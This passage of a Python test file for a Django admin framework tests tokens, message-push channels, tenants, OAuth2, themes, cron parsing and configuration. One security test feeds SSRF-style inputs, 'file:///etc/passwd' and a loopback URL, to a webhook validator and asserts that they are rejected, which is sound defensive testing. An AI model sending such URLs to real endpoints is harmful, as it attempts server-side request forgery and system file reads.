            path='/static/layui/pages/config.html', permission='config:view',
        )
        command = Command()
        command.stdout = StringIO()
        command._ensure_1170_menus()
        token.refresh_from_db()
        plugin.refresh_from_db()
        self.assertEqual(token.parent_id, permission.pk)
        self.assertEqual(token.sort, 8)
        self.assertEqual(token.path, '/static/layui/pages/token.html')
        self.assertEqual(plugin.parent_id, system.pk)
        self.assertEqual(plugin.sort, 5)
        self.assertEqual(plugin.name_zh_hans, '插件管理')
        self.assertEqual(plugin.path, '/ops/plugin-dependencies')
        self.assertEqual(plugin.permission, 'plugin:view')

    def test_indexes_soft_delete_message_push_and_refresh_token(self):
        import json
        from django.contrib.auth import get_user_model
        from .models import (
            AuthToken, Menu, MessageChannel, MessageSendLog, OperationLog,
        )
        from .token_auth import verify_token

        menu_indexes = {index.name for index in Menu._meta.indexes}
        log_indexes = {index.name for index in OperationLog._meta.indexes}
        self.assertIn('idx_menu_permission', menu_indexes)
        self.assertIn('idx_menu_del_type_status', menu_indexes)
        self.assertIn('idx_menu_status_permission', menu_indexes)
        self.assertIn('idx_oplog_deleted_status_time', log_indexes)
        self.assertIn('idx_oplog_del_module_status', log_indexes)

        menu = Menu.objects.create(name='临时软删除菜单', menu_type=2, sort=99)
        menu.soft_delete()
        self.assertFalse(Menu.objects.filter(pk=menu.pk).exists())
        self.assertTrue(Menu.all_objects.filter(pk=menu.pk).exists())
        Menu.all_objects.filter(pk=menu.pk).delete()

        log = OperationLog.objects.create(action='临时日志')
        log.soft_delete()
        self.assertFalse(OperationLog.objects.filter(pk=log.pk).exists())
        self.assertTrue(OperationLog.all_objects.filter(pk=log.pk).exists())
        OperationLog.all_objects.filter(pk=log.pk).delete()

        User = get_user_model()
        user = User.objects.create_superuser(
            username='push_admin', password='pass12345', email='push@example.com',
        )
        login = self.client.post('/admin/api/rbac/login/', {
            'username': 'push_admin', 'password': 'pass12345',
        }, content_type='application/json')
        self.assertEqual(login.status_code, 200)
        pair = login.json()['data']
        self.assertTrue(pair.get('refresh_token'))
        self.assertEqual(
            AuthToken.objects.filter(user=user).exclude(refresh_jti__isnull=True).count(), 1,
        )

        refreshed = self.client.post('/admin/api/rbac/token/refresh/', {
            'refresh_token': pair['refresh_token'],
        }, content_type='application/json')
        self.assertEqual(refreshed.status_code, 200)
        new_pair = refreshed.json()['data']
        self.assertNotEqual(new_pair['access_token'], pair['token'])
        self.assertFalse(verify_token(pair['token'])['valid'])
        self.assertTrue(verify_token(new_pair['access_token'])['valid'])

        force_login_with_token(self.client, user)
        created = self.client.post('/admin/api/rbac/message/channels/create/', {
            'name': '测试 Webhook', 'code': 'test_webhook', 'channel_type': 'api',
            'config': {'endpoint': 'https://example.com/hook', 'token': 'secret-value'},
            'enabled': True,
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200, created.content[:200])
        channel_id = created.json()['data']['id']
        listed = self.client.get('/admin/api/rbac/message/channels/')
        self.assertEqual(listed.status_code, 200)
        row = listed.json()['data']['list'][0]
        self.assertEqual(row['config']['token'], '******')
        self.assertEqual(row['config']['endpoint'], '******')

        # 外发 HTTP 必须 mock，避免集成测试依赖外网可用性
        from unittest import mock
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value.text = '{}'
            tested = self.client.post(
                '/admin/api/rbac/message/channels/%s/test/' % channel_id,
                {}, content_type='application/json',
            )
        self.assertEqual(tested.status_code, 200, tested.content[:200])
        with mock.patch('django_layuix.rbac.message_push._resolve_safe_ip',
                        side_effect=lambda url: (url, 'example.com', 443, '93.184.216.34')), \
             mock.patch('django_layuix.rbac.message_push._HTTP_CLIENT') as client:
            client.request.return_value.text = '{}'
            sent = self.client.post('/admin/api/rbac/message/send/', {
                'channel_id': channel_id, 'subject': '测试', 'content': '正文',
            }, content_type='application/json')
        self.assertEqual(sent.status_code, 200, sent.content[:200])
        self.assertGreaterEqual(MessageSendLog.objects.filter(channel_id=channel_id).count(), 2)

        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/token.html').read_text(
            encoding='utf-8-sig'
        )
        for marker in ('id="tokenKeyword"', 'id="searchTokensBtn"', 'id="tokenStatusFilter"'):
            self.assertIn(marker, page)

    def test_message_template_and_realtime_test_send(self):
        """消息模板 CRUD、测试接口真实发送、发送记录字段映射完整。"""
        from unittest import mock
        from django.contrib.auth import get_user_model
        from .models import MessageChannel, MessageSendLog, MessageTemplate

        User = get_user_model()
        user = User.objects.create_superuser(
            username='msg_tpl_admin', password='pass12345', email='msg@example.com',
        )
        force_login_with_token(self.client, user)

        created = self.client.post('/admin/api/rbac/message/templates/create/', {
            'name': '运维告警', 'code': 'ops_alert',
            'subject': '告警通知', 'content': '系统出现异常，请及时处理。', 'sort': 5,
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200, created.content[:200])
        tpl_id = created.json()['data']['id']

        listed = self.client.get('/admin/api/rbac/message/templates/')
        self.assertEqual(listed.status_code, 200)
        self.assertIn('ops_alert', [row['code'] for row in listed.json()['data']['list']])

        updated = self.client.post('/admin/api/rbac/message/templates/%s/update/' % tpl_id, {
            'subject': '紧急告警',
        }, content_type='application/json')
        self.assertEqual(updated.status_code, 200)
        self.assertEqual(updated.json()['data']['subject'], '紧急告警')

        with mock.patch('django_layuix.rbac.message_push._validate_webhook_url',
                        side_effect=lambda url: url):
            channel = self.client.post('/admin/api/rbac/message/channels/create/', {
                'name': '测试群机器人', 'code': 'test_ding',
                'channel_type': 'dingtalk',
                'config': {'webhook': 'https://oapi.dingtalk.com/robot/send?access_token=demo'},
                'enabled': True,
            }, content_type='application/json')
        self.assertEqual(channel.status_code, 200, channel.content[:200])
        ch_id = channel.json()['data']['id']

        # 测试接口默认真实发送：mock 掉 URL 解析与 HTTP，验证适配器确实走到 _http_post
        with mock.patch('django_layuix.rbac.message_push._validate_webhook_url',
                        side_effect=lambda url: url), \
             mock.patch('django_layuix.rbac.message_push._http_post',
                        return_value='{"ok":true}') as post_mock:
            tested = self.client.post('/admin/api/rbac/message/channels/%s/test/' % ch_id,
                                      {}, content_type='application/json')
        self.assertEqual(tested.status_code, 200)
        self.assertEqual(tested.json()['data']['test']['status'], 'success')
        self.assertEqual(post_mock.call_count, 1)

        # 模板发送：目标与模板信息写入日志
        with mock.patch('django_layuix.rbac.message_push._validate_webhook_url',
                        side_effect=lambda url: url), \
             mock.patch('django_layuix.rbac.message_push._http_post',
                        return_value='{"ok":true}'):
            sent = self.client.post('/admin/api/rbac/message/send/', {
                'channel_id': ch_id, 'template_id': tpl_id,
                'targets': '运维群', 'recipients': 'user@example.com',
            }, content_type='application/json')
        self.assertEqual(sent.status_code, 200, sent.content[:200])
        log = MessageSendLog.objects.filter(channel_id=ch_id).order_by('-id').first()
        self.assertEqual(log.subject, '紧急告警')
        self.assertEqual(log.targets, '运维群')
        self.assertEqual(log.template_id, tpl_id)

        logs = self.client.get('/admin/api/rbac/message/logs/')
        self.assertEqual(logs.status_code, 200)
        log_row = next(row for row in logs.json()['data']['list'] if row['id'] == log.pk)
        self.assertEqual(log_row['channel_type_label'], '钉钉')
        self.assertEqual(log_row['targets'], '运维群')
        self.assertEqual(log_row['template_name'], '运维告警')

        removed = self.client.post('/admin/api/rbac/message/templates/%s/delete/' % tpl_id,
                                   {}, content_type='application/json')
        self.assertEqual(removed.status_code, 200)
        self.assertFalse(MessageTemplate.objects.filter(pk=tpl_id).exists())

    def test_review_security_and_data_fixes(self):
        from pathlib import Path

        from django_layuix.management.commands.sync_db_comments import (
            _mysql_modify_comment_sql,
        )
        from .message_push import MessagePushError, _validate_webhook_url
        from .models import AuthToken, MessageChannel
        from .views import _merge_masked_config

        merged = _merge_masked_config(
            {'token': 'real-secret', 'headers': {'Authorization': 'Bearer real'}},
            {'token': '******', 'headers': {'Authorization': '******'}},
        )
        self.assertEqual(merged['token'], 'real-secret')
        self.assertEqual(merged['headers']['Authorization'], 'Bearer real')

        masked = MessageChannel.mask_config({
            'webhook': 'https://example.com/hook?key=abc',
            'endpoint': 'https://example.com/api',
        })
        self.assertEqual(masked['webhook'], '******')
        self.assertEqual(masked['endpoint'], '******')

        with self.assertRaises(MessagePushError):
            _validate_webhook_url('http://127.0.0.1/hook')
        with self.assertRaises(MessagePushError):
            _validate_webhook_url('file:///etc/passwd')

        string_default_sql = _mysql_modify_comment_sql(
            'sys_menu', 'name', '菜单名称', {
                'column_type': 'varchar(50)', 'nullable': False,
                'default': '', 'extra': '',
                'charset': 'utf8mb4', 'collation': 'utf8mb4_unicode_ci',
            },
        )
        self.assertIn("DEFAULT ''", string_default_sql)
        self.assertIn("COMMENT '菜单名称'", string_default_sql)

        self.assertTrue(AuthToken._meta.get_field('refresh_jti').unique)
        self.assertTrue(AuthToken._meta.get_field('refresh_jti').null)
        self.assertEqual(AuthToken._meta.get_field('user_agent').max_length, 512)

        root = Path(__file__).resolve().parents[2]
        common_js = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        for marker in (
            'function getRefreshToken', 'function refreshApiToken',
            'applyDataPermissions',
        ):
            self.assertIn(marker, common_js)

        from .permission_registry import permission_catalog
        catalog = permission_catalog()
        self.assertLessEqual(len(catalog), 100)
        self.assertIn('dashboard:view', catalog)
        self.assertIn('message:send', catalog)
        self.assertNotIn('dashboard:add', catalog)

        message_page = (root / 'django_layuix/static/layui/pages/message.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("t('message.config.webhook')", message_page)
        self.assertNotIn('企业微信', message_page)

    def test_enterprise_capabilities_are_available(self):
        from django.contrib.auth import get_user_model

        from .enterprise import hash_client_secret
        from .models import (
            BatchTask, OAuth2Client, PluginConfig, Tenant, TenantMembership,
        )

        User = get_user_model()
        user = User.objects.create_superuser(
            username='enterprise_admin', password='pass12345',
            email='enterprise@example.com',
        )
        force_login_with_token(self.client, user)

        tenant = Tenant.objects.create(name='默认租户', code='default')
        TenantMembership.objects.create(
            tenant=tenant, user=user, is_default=True,
        )
        current = self.client.get('/admin/api/rbac/tenants/current/')
        self.assertEqual(current.status_code, 200)
        self.assertEqual(current.json()['data']['tenant']['code'], 'default')
        switched = self.client.post('/admin/api/rbac/tenants/switch/', {
            'tenant_id': tenant.pk,
        }, content_type='application/json')
        self.assertEqual(switched.status_code, 200)

        created = self.client.post('/admin/api/rbac/tenants/manage/', {
            'code': 'tenant001', 'name': '租户001号', 'description': '第一个数据',
            'status': True,
        }, content_type='application/json')
        self.assertEqual(created.status_code, 200)
        created_id = created.json()['data']['id']
        self.assertTrue(TenantMembership.objects.filter(
            tenant_id=created_id, user=user, status=True
        ).exists())
        listed = self.client.get('/admin/api/rbac/tenants/').json()['data']['list']
        self.assertIn('tenant001', [row['code'] for row in listed])
        current = self.client.get('/admin/api/rbac/tenants/current/').json()['data']
        self.assertIn(created_id, current['available'])
        switched = self.client.post('/admin/api/rbac/tenants/switch/', {
            'tenant_id': created_id,
        }, content_type='application/json')
        self.assertEqual(switched.status_code, 200)

        client_row = OAuth2Client.objects.create(
            client_id='test-client',
            client_secret_hash=hash_client_secret('test-secret'),
            name='测试客户端',
            redirect_uris=['https://example.com/callback'],
            grant_types=['authorization_code', 'client_credentials', 'refresh_token'],
            scopes=['read'],
        )
        token = self.client.post('/admin/api/rbac/oauth2/token/', {
            'grant_type': 'client_credentials', 'client_id': client_row.client_id,
            'client_secret': 'test-secret', 'scope': 'read',
        }, content_type='application/json')
        self.assertEqual(token.status_code, 200)
        access_token = token.json()['access_token']
        userinfo = self.client.get(
            '/admin/api/rbac/oauth2/userinfo/',
            HTTP_AUTHORIZATION='Bearer ' + access_token,
        )
        self.assertEqual(userinfo.status_code, 200)
        self.assertEqual(userinfo.json()['client_id'], 'test-client')

        config = self.client.post('/admin/api/rbac/plugins/demo/config/', {
            'config': {'enabled_feature': True},
        }, content_type='application/json')
        self.assertEqual(config.status_code, 200)
        self.assertTrue(PluginConfig.objects.filter(plugin_key='demo').exists())

        debug = self.client.post('/admin/api/rbac/abac/debug/', {
            'expression': "resource.owner_id == user.id",
            'context': {'user': {'id': 1}, 'resource': {'owner_id': 1}},
        }, content_type='application/json')
        self.assertEqual(debug.status_code, 200)
        self.assertTrue(debug.json()['data']['result']['allowed'])
        self.assertLessEqual(len(debug.json()['data']['hits']), 20)

        routes = self.client.get('/admin/api/rbac/current-user/routes/')
        self.assertEqual(routes.status_code, 200)
        self.assertIn('routes', routes.json()['data'])

        task = self.client.post('/admin/api/rbac/batch-tasks/update/', {
            'task_key': 'unit-test', 'name': '单测任务',
            'status': 'running', 'total': 10, 'completed': 5,
        }, content_type='application/json')
        self.assertEqual(task.status_code, 200)
        self.assertEqual(BatchTask.objects.get(task_key='unit-test').percent, 50)

    def test_permission_labels_and_stale_catalog_cleanup(self):
        from .models import Menu
        from .permission_registry import (
            permission_catalog, permission_label, register_page_permissions,
        )

        for code in permission_catalog():
            label = permission_label(code, 'zh-hans')
            prefix = code.split(':', 1)[0]
            self.assertFalse(label.startswith(prefix + '-'), code)
            self.assertFalse(label.startswith(prefix + '_'), code)
        self.assertEqual(permission_label('position_change:add', 'zh-hans'), '新建调岗申请')

        ghost = Menu.objects.create(
            name='幽灵权限', menu_type=3, plugin_key='permission_catalog',
            permission_source='builtin', permission='position_change:import',
        )
        register_page_permissions()
        self.assertFalse(
            Menu.all_objects.filter(pk=ghost.pk).exists()
        )

    def test_role_grant_dialog_uses_layui_tree_pack(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/role.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('.layui-tree-pack', source)
        self.assertNotIn('.layui-tree-child', source)
        self.assertIn("addClass('layui-tree-spread')", source)
        self.assertIn("removeClass('layui-tree-spread')", source)
        self.assertIn(
            "area: ['820px', Math.min(720, Math.max(420, window.innerHeight - 40)) + 'px']",
            source,
        )
        self.assertIn("maxHeight: Math.max(280, window.innerHeight - 100) + 'px'", source)
        self.assertIn('height: clamp(160px, calc(100vh - 330px), 440px)', source)
        self.assertIn('position: sticky; bottom: 0;', source)

    def test_custom_theme_editor_api(self):
        from django.contrib.auth import get_user_model

        from .custom_theme import build_theme_css, normalize_theme

        User = get_user_model()
        user = User.objects.create_user(
            username='theme_user', password='pass12345', is_superuser=True,
        )
        visitor = User.objects.create_user(
            username='theme_visitor', password='pass12345',
        )
        force_login_with_token(self.client, visitor)
        denied = self.client.get('/admin/api/rbac/theme/custom/')
        self.assertEqual(denied.status_code, 403)

        force_login_with_token(self.client, user)
        current = self.client.get('/admin/api/rbac/theme/custom/')
        self.assertEqual(current.status_code, 200)
        self.assertEqual(current.json()['data']['variables']['primary'], '#1e9fff')

        saved = self.client.post('/admin/api/rbac/theme/custom/', {
            'variables': {'primary': '#ff0000', 'cardBg': '#123456'},
        }, content_type='application/json')
        self.assertEqual(saved.status_code, 200)
        user.refresh_from_db()
        self.assertEqual(user.custom_theme['primary'], '#ff0000')
        self.assertIn('--primary-color: #ff0000', saved.json()['data']['css'])

        normalized = normalize_theme({'primary': 'not-a-color', 'success': '#0f0'})
        self.assertEqual(normalized['primary'], '#1e9fff')
        self.assertEqual(normalized['success'], '#00ff00')
        self.assertIn('--success-color: #00ff00', build_theme_css(normalized))

        reset = self.client.post('/admin/api/rbac/theme/custom/', {
            'action': 'reset',
        }, content_type='application/json')
        self.assertEqual(reset.status_code, 200)
        user.refresh_from_db()
        self.assertEqual(user.custom_theme['primary'], '#1e9fff')

        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/theme-editor.html').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn('id="themeSaveBtn"', page)
        self.assertIn('id="themeExportBtn"', page)
        common_js = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn(
            "'/static/layui/pages/theme-editor.html': 'theme:view'", common_js
        )

    def test_job_level_menu_uses_valid_icon(self):
        root = Path(__file__).resolve().parents[2]
        init_source = (
            root / 'django_layuix/rbac/management/commands/init_menu.py'
        ).read_text(encoding='utf-8-sig')
        self.assertEqual(init_source.count('layui-icon-rank'), 1)
        self.assertIn("'layui-icon-rank': 'layui-icon-senior'", init_source)
        common = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8-sig'
        )
        self.assertIn("'layui-icon-senior'", common)

    def test_tree_table_options_include_async_defaults(self):
        root = Path(__file__).resolve().parents[2]
        for page_name in ('menu.html', 'region.html'):
            source = (
                root / ('django_layuix/static/layui/pages/' + page_name)
            ).read_text(encoding='utf-8-sig')
            self.assertIn("async: {enable: false}", source, page_name)
            self.assertIn("callback: {}", source, page_name)
            self.assertIn("children: 'children'", source, page_name)

    def test_theme_only_skips_db_config_lookup(self):
        """theme_only=True 时模板标签只读 settings，不查询 SystemConfig。"""
        from django.test import override_settings
        from django_layuix.templatetags.layui_tags import _get_db_config

        with override_settings(LAYUI_CONFIG={'theme_only': True, 'system_name': 'Theme Only'}):
            with mock.patch('django_layuix.rbac.models.SystemConfig.objects.filter') as db:
                value = _get_db_config('system_name', 'default')
        self.assertEqual(value, 'Theme Only')
        db.assert_not_called()

    def test_review_critical_fixes(self):
        """审查修复：ai 无重复监控代码、SSH 凭据可解析、ARQ 协程用 sync_to_async。"""
        import inspect
        from django_layuix.ai import views as ai_views
        from django_layuix.ops.models import Server, Credential
        from django_layuix.integrations import arq

        # ai/views.py 不应引用 ops 的 MonitorPlatform
        self.assertNotIn('MonitorPlatform', inspect.getsource(ai_views))
        self.assertFalse(hasattr(ai_views, 'monitor_platform_list'))

        # get_ssh_client 使用 resolve_credentials 而非未定义变量
        src = inspect.getsource(Server.get_ssh_client)
        self.assertIn('resolve_credentials()', src)
        self.assertNotIn('password=self.password', src)

        # ARQ 入口是 async 且用 sync_to_async
        self.assertTrue(inspect.iscoroutinefunction(arq.run_scheduled_command))
        self.assertIn('sync_to_async', inspect.getsource(arq.run_scheduled_command))

    @staticmethod
    def _poll_scheduled_commands_at(clock, rows):
        """固定“当前时间”运行一次动态轮询，返回同步执行体 mock。"""
        import asyncio
        from datetime import datetime as real_datetime
        from unittest import mock

        from django_layuix.integrations import arq
        from django_layuix.ops.models import ScheduledCommand

        class FrozenDatetime(real_datetime):
            @classmethod
            def now(cls, tz=None):
                return clock

        runner = mock.Mock()
        with mock.patch.object(
            ScheduledCommand.objects, 'filter', return_value=rows
        ), mock.patch.object(
            arq, '_run_scheduled_command_sync', runner
        ), mock.patch(
            'datetime.datetime', FrozenDatetime
        ):
            asyncio.run(arq.poll_scheduled_commands(None))
        return runner

    def test_review_current_fixes(self):
        """审查当前代码：非法cron抛错、轮询 job 动态化、非字符串输入不500。"""
        import json
        from unittest import mock
        from django.test import RequestFactory
        from django_layuix.integrations import arq
        from django_layuix.integrations.arq import parse_cron_field, build_cron_jobs
        from django_layuix.rbac.views import config_create

        # 非法段仍必须抛错；但 build_cron_jobs 不再按 rows 生成静态 job。
        for bad in ('bad', '1-abc', '5-2'):
            with self.assertRaises(ValueError):
                parse_cron_field(bad)

        class FakeRow:
            def __init__(self, expression):
                self.pk = 1
                self.cron_expression = expression

        fake_arq = mock.Mock()
        fake_arq.cron.side_effect = lambda coroutine, **kw: {
            'coroutine': coroutine, **kw,
        }
        with mock.patch.dict('sys.modules', {'arq': fake_arq}):
            jobs = build_cron_jobs([FakeRow('bad * * * *')])
        self.assertEqual(len(jobs), 1)
        self.assertIs(jobs[0]['coroutine'], arq.poll_scheduled_commands)
        self.assertEqual(jobs[0]['minute'], list(range(60)))

        # 非字符串 key 不再 500（str() 转换后校验）
        req = RequestFactory().post('/create/',
            data=json.dumps({'key': 123, 'value': 'x', 'config_type': 'string'}),
            content_type='application/json')
        req.user = self.admin
        resp = config_create(req)
        self.assertNotEqual(resp.status_code, 500)
        self.assertEqual(resp.status_code, 200)  # str(123)='123' 合法键

    def test_review_20_fixes(self):
        """审查最近20次改动：cron边界、动态轮询、JSON空串、boolean真值。"""
        from unittest import mock
        from django_layuix.integrations import arq
        from django_layuix.integrations.arq import parse_cron_field, build_cron_jobs
        from django_layuix.rbac.views import _validate_config_value

        # cron */0 明确报错，不再让 worker 启动失败
        with self.assertRaises(ValueError):
            parse_cron_field('*/0', 0, 59)

        class FakeRow:
            def __init__(self, expr):
                self.pk = 1
                self.cron_expression = expr

        fake_arq = mock.Mock()
        fake_arq.cron.side_effect = lambda coroutine, **kw: {
            'coroutine': coroutine, **kw,
        }
        with mock.patch.dict('sys.modules', {'arq': fake_arq}):
            jobs = build_cron_jobs([FakeRow('*/5 * * * */0')])
        # 非法静态表达式不影响唯一一条每分钟动态轮询 job。
        self.assertEqual(len(jobs), 1)
        self.assertIs(jobs[0]['coroutine'], arq.poll_scheduled_commands)
        self.assertEqual(jobs[0]['minute'], list(range(60)))

        # JSON 空串允许清空
        self.assertIsNone(_validate_config_value('json', ''))
        # boolean 历史真值写法通过校验
        for v in ('1', 'true', 'True', 'yes', 'on', '是', '启用', '0', 'false', '否'):
            self.assertIsNone(_validate_config_value('boolean', v), v)

    def test_boolean_default_config_and_truthy_compat(self):
        """8种类型都有默认项；as_bool 兼容历史真值写法；注册开关可用。"""
        import json
        from unittest import mock
        from django.test import RequestFactory, override_settings
        from django_layuix.rbac.defaults import get_default_configs, as_bool
        from django_layuix.rbac.views import register
        from .models import SystemConfig

        types = {item['config_type'] for item in get_default_configs()}
        self.assertEqual(
            types,
            {'string', 'integer', 'boolean', 'json', 'image', 'color', 'text', 'url'},
        )

        for truthy in (True, 1, '1', 'true', 'True', 'yes', 'on', 'active', '是', '启用'):
            self.assertTrue(as_bool(truthy), repr(truthy))
        for falsy in (False, 0, '0', 'false', 'False', 'no', 'off', '', None):
            self.assertFalse(as_bool(falsy), repr(falsy))
        self.assertTrue(as_bool('unknown', True))
        self.assertFalse(as_bool('unknown', False))

        req = RequestFactory().post('/register/',
            data=json.dumps({'username': 'u1', 'password': 'pass12345'}),
            content_type='application/json')
        # 无 DB 行 + settings 关闭 → 403
        with override_settings(LAYUI_ALLOW_REGISTRATION=False):
            self.assertEqual(register(req).status_code, 403)
        # DB 仍默认 false → 403
        SystemConfig.objects.update_or_create(
            key='allow_registration',
            defaults={'value': 'false', 'config_type': 'boolean', 'is_default': True},
        )
        with override_settings(LAYUI_ALLOW_REGISTRATION=False):
            self.assertEqual(register(req).status_code, 403)
        # 后台改为 'True'（历史写法）→ 不再 403（进入后续用户名校验）
        SystemConfig.objects.filter(key='allow_registration').update(
            value='True', is_default=False)
        with override_settings(LAYUI_ALLOW_REGISTRATION=False):
            resp = register(req)
        self.assertNotEqual(resp.status_code, 403)

    def test_all_eight_config_types_supported(self):
        """8 种配置类型：后端校验 + 前端下拉/映射齐全。"""
        from django_layuix.rbac.views import _validate_config_value
        from django_layuix.rbac.models import SystemConfig

        expected = {'string', 'integer', 'boolean', 'json', 'image', 'color', 'text', 'url'}
        actual = {choice[0] for choice in SystemConfig.CONFIG_TYPE_CHOICES}
        self.assertEqual(actual, expected)

        # 合法值全部通过
        valid = {
            'string': 'abc', 'integer': '42', 'boolean': 'true',
            'json': '{"a":1}', 'image': 'https://example.com/a.png',
            'color': '#1e9fff', 'text': 'hello', 'url': 'https://example.com',
        }
        for kind, value in valid.items():
            self.assertIsNone(_validate_config_value(kind, value), kind)

        # 非法值被拒绝
        self.assertIsNotNone(_validate_config_value('integer', 'abc'))
        self.assertIsNotNone(_validate_config_value('boolean', 'maybe'))
        self.assertIsNotNone(_validate_config_value('json', '{bad'))
        self.assertIsNotNone(_validate_config_value('url', 'not-a-url'))
        self.assertIsNotNone(_validate_config_value('color', 'red'))

        # 前端 8 个 option + 两个映射表都含 url
        from pathlib import Path as _Path
        root = _Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/config.html').read_text(encoding='utf-8')
        for kind in expected:
            self.assertIn('<option value="%s">' % kind, page)
        self.assertIn("'url': 'url'", page)
        self.assertIn("'url': t('config.type.url')", page)

    def test_settings_templates_exist_and_scoped(self):
        """分场景 settings 模板存在且场景 App 组合正确。"""
        import ast
        from pathlib import Path as _Path

        root = _Path(__file__).resolve().parents[2]
        tpl_dir = root / 'django_layuix' / 'settings_templates'
        self.assertTrue((tpl_dir / 'README.md').exists())
        expected = {
            'settings_theme.py': {'django_layuix'},
            'settings_rbac.py': {'django_layuix', 'django_layuix.rbac'},
            'settings_ops.py': {'django_layuix', 'django_layuix.rbac', 'django_layuix.ops'},
            'settings_ai.py': {'django_layuix', 'django_layuix.rbac', 'django_layuix.ai'},
            'settings_all.py': {'django_layuix', 'django_layuix.rbac',
                                'django_layuix.ops', 'django_layuix.ai'},
        }
        for filename, apps in expected.items():
            path = tpl_dir / filename
            self.assertTrue(path.exists(), filename)
            src = path.read_text(encoding='utf-8')
            tree = ast.parse(src)
            found = set()
            for node in ast.walk(tree):
                if isinstance(node, ast.Assign):
                    for target in node.targets:
                        if isinstance(target, ast.Name) and target.id == 'INSTALLED_APPS':
                            found = {
                                elt.value for elt in node.value.elts
                                if isinstance(elt, ast.Constant)
                                and str(elt.value).startswith('django_layuix')
                            }
            self.assertEqual(found, apps, filename)
            # 单文件自包含：不得依赖其它模板
            self.assertNotIn('from settings_', src, filename)
            # 单文件内每个关键配置只定义一次，不能有重复覆盖
            for key in ('LAYUI_CONFIG', 'INSTALLED_APPS', 'MIDDLEWARE', 'SECRET_KEY'):
                self.assertEqual(
                    len([ln for ln in src.splitlines() if ln.startswith(key + ' = ')]),
                    1, '%s 在 %s 中重复定义' % (key, filename),
                )
            # 模板基础项：密钥/调试/域名改为环境变量驱动，其余沿用官方结构
            for official in (
                "os.environ.get('DJANGO_SECRET_KEY'",
                "DEBUG = os.environ.get('DJANGO_DEBUG', '0') == '1'",
                "os.environ.get('DJANGO_ALLOWED_HOSTS'",
                "AUTH_PASSWORD_VALIDATORS = [",
                "EMAIL_BACKEND = 'django.core.mail.backends.console.EmailBackend'",
            ):
                self.assertIn(official, src, filename)
            # 非主题场景必须定义 UserProfile，否则与 auth.User 冲突 E304
            if filename != 'settings_theme.py':
                self.assertIn("AUTH_USER_MODEL = 'django_layuix_rbac.UserProfile'", src, filename)

    def test_settings_templates_include_terminal_config(self):
        """四套含运维场景的 settings 模板必须集中声明终端四项配置。"""
        tpl_dir = Path(__file__).resolve().parents[1] / 'settings_templates'
        keys = (
            'LAYUIX_OPS_TERMINAL_WS_BASE_URL',
            'LAYUIX_OPS_TERMINAL_TICKET_TTL_SECONDS',
            'LAYUIX_OPS_TERMINAL_MAX_SECONDS',
            'LAYUIX_OPS_TERMINAL_ALLOWED_ORIGINS',
        )
        for filename in ('settings_ops.py', 'settings_rbac.py',
                         'settings_ai.py', 'settings_all.py'):
            source = (tpl_dir / filename).read_text(encoding='utf-8-sig')
            with self.subTest(template=filename):
                for key in keys:
                    self.assertIn(key, source)

    def test_config_priority_default_vs_explicit(self):
        """配置优先级：DB 默认值不覆盖 settings 显式值；后台改过的值仍优先。"""
        from django.core.management import call_command
        from django.test import override_settings, RequestFactory
        from django_layuix.admin import LayuiAdminSite
        from django_layuix.rbac.defaults import resolve_config_value, get_default_value
        from .models import SystemConfig

        # 纯函数级：基于 is_default 布尔，而非值比较
        self.assertEqual(resolve_config_value('Mine', 'Django Layuix Admin', True), 'Mine')
        self.assertEqual(resolve_config_value('Mine', 'Edited', False), 'Edited')
        self.assertEqual(resolve_config_value('Mine', 'Django Layuix Admin', False), 'Django Layuix Admin')
        self.assertEqual(resolve_config_value(None, 'Edited', True), 'Edited')
        self.assertEqual(get_default_value('system_name'), 'Django Layuix Admin')

        # 端到端：init_menu 写入默认值（is_default=True），settings 显式值生效
        call_command('init_menu', verbosity=0)
        row = SystemConfig.objects.filter(key='system_name').first()
        self.assertEqual(row.value, get_default_value('system_name'))
        self.assertTrue(row.is_default)

        req = RequestFactory().get('/admin/')
        req.user = self.admin
        with override_settings(LAYUI_CONFIG={'system_name': 'MyCompany Admin'}):
            ctx = LayuiAdminSite().each_context(req)
        self.assertEqual(ctx['layui_config']['system_name'], 'MyCompany Admin')

        # 后台显式改过（is_default=False）→ DB 优先，即使值改回与库默认值相同
        SystemConfig.objects.filter(key='system_name').update(
            value='Admin Edited Name', is_default=False)
        with override_settings(LAYUI_CONFIG={'system_name': 'MyCompany Admin'}):
            ctx = LayuiAdminSite().each_context(req)
        self.assertEqual(ctx['layui_config']['system_name'], 'Admin Edited Name')

        SystemConfig.objects.filter(key='system_name').update(
            value=get_default_value('system_name'), is_default=False)
        with override_settings(LAYUI_CONFIG={'system_name': 'MyCompany Admin'}):
            ctx = LayuiAdminSite().each_context(req)
        self.assertEqual(ctx['layui_config']['system_name'], get_default_value('system_name'))

        # --force 重置为库默认值后，settings 再次生效
        call_command('init_menu', verbosity=0, force=True)
        self.assertTrue(SystemConfig.objects.filter(key='system_name').first().is_default)
        with override_settings(LAYUI_CONFIG={'system_name': 'MyCompany Admin'}):
            ctx = LayuiAdminSite().each_context(req)
        self.assertEqual(ctx['layui_config']['system_name'], 'MyCompany Admin')

    def test_fernet_rotation_and_migration_command(self):
        """密钥轮换：旧密钥解密、新密钥加密；迁移命令覆盖三个模型。"""
        import io
        import os
        from unittest import mock
        from cryptography.fernet import Fernet
        from django.core.management import call_command
        from django_layuix.ops.crypto import (
            encrypt, decrypt, ENV_KEY, ENV_OLD_KEYS,
        )
        from django_layuix.ops.models import Server, Credential, MonitorPlatform

        old_key, new_key = Fernet.generate_key().decode(), Fernet.generate_key().decode()
        with mock.patch.dict(os.environ, {ENV_KEY: old_key}, clear=True):
            old_cipher = encrypt('secret')

